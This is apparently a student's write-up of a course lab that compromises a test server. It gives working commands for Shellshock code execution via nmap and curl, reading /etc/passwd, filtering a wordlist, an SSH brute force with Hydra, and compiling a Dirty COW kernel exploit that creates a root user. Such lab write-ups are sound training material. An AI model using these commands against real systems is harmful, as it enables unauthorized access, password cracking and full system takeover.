# Pregaming with Vulnerabilities

Using nmap with the -A flag yielded a lot of results, notably that the server was running Apache 2.2.15 on port 80 and OpenSSH 5.3 on port 22. 

There's also a application you can download called nmaptocsv, which as the name implies, generates csv files from nmap data. This can be done like so:

```bash
sudo apt update
sudo apt install python3-pip
sudo pip install nmaptocsv 
```

```bash
sudo nmap -sT -sV --top-ports=100 10.0.5.23 -Pn -oG top100.txt
nmaptocsv -i top100.txt -d ‘,’
```

I then checked to see if that version of Apache had any exploits on www.exploit-db.com and found that it was vulnerable to the shellshock exploit, as the professor described. This means the server was open to arbitrary code execution. I used the exploit like so via nmap:

```bash
sudo nmap -sV -p 80 --script http-shellshock --script-args uri=/cgi-bin/status,cmd="echo ; echo ; /bin/ls -l" 10.0.5.23
```

The items in cmd= were the commands I ran, which allowed me to do things like ls or cat. I got a list of users by doing:

```bash
sudo nmap -sV -p 80 --script http-shellshock --script-args uri=/cgi-bin/status,cmd="echo ; echo ; /bin/cat /etc/passwd" 10.0.5.23
```

This is how I found the user samwise.

As a side note, it is possible to also run commands through curl using this method:

```bash
curl -H 'User-Agent: () { :; }; echo ; echo ; /bin/ls ' bash -s :'' http://[ip here]/cgi-bin/status
```

# Password List Generation
First things first, create a password list of possible passwords to work with. For this, I used Kali's rockyou.txt list found in /usr/share/wordlists/ and then grepped out strings that had to do with the known username. Since I knew the username was samwise, I did the following:

```bash
cat rockyou.txt | grep sam -i | grep wise -i > sam.txt
```

This put the generated list through a filter which was then outputted to sam.txt. This list had around 30 passwords to try. Next step was a little more challenging.

# Hydra Brute Forcing
The first step to this was fixing Hydra to work with the old version of Linux I was attacking. In order to do this, I changed some settings in the /etc/ssh/ssh_config file. I had to append this under "Host *" and then restart the ssh service:

```bash
Host *
    HostKeyAlgorithms ssh-rsa,ssh-dss
```

Then it was smooth sailing after resetting ssh. The actual hydra command I ran was the following:

```bash
hydra -l samwise -P sam.txt [ip address of target] -t 4 ssh
```

There's a lot here, so let me break it down: -l is for the username of the account I am trying to breach. -P is an input file of passwords. -t is the amount of tasks running at the same time. ssh is specifying the service. -o with a file name can output the results to a file. Doing this yielded one password that worked!

# Root Escalation

After obtaining user level access to the system, it was time to get root level access. This was quite simple, as I utilized searchsploit to get a bunch of exploits that are available for the version of Linux I was running. 

```bash
searchsploit Linux Kernel 2.6
```

After finding a suitable exploit that would get me root access, I downloaded it with the following command:

```bash
searchsploit -m 40839
```

I then copied the file over to the target machine via scp with the samwise user. I then compiled the exploit on the target machine as the samwise user with the following parameters:

```bash
gcc 40839.c -o cow -lpthread -lcrypt
```

The -l followed by a name is the library to include in compilation, the -o is the output file flag followed by the output file name, and the .c file is the input.

I ran the exploit by doing this:

```bash
./cow
```

This exploit created a new user with a password I chose that had root privileges. From there, it's game over for the targeted machine.

# Reflection
Overall, I only really struggled on the part that dealt with hydra due to an ssh configuration issue and the older version of OpenSSH on the server that was being attacked. The solution was provided on the canvas shell, and I described it above in the hydra section, as it stumped me for over four hours. 

To avoid this, I created my own Python script with Paramiko in order to test passwords, which can be found in my Week04 folder shortly. After I got hydra working I abandoned it, but I am curious to see if it works properly with the password file I used in hydra. The downside with this was that it was really slow, however, with my knowledge of threading in Python, in theory I could have sped it up by breaking up the list into sublists for each thread to work on.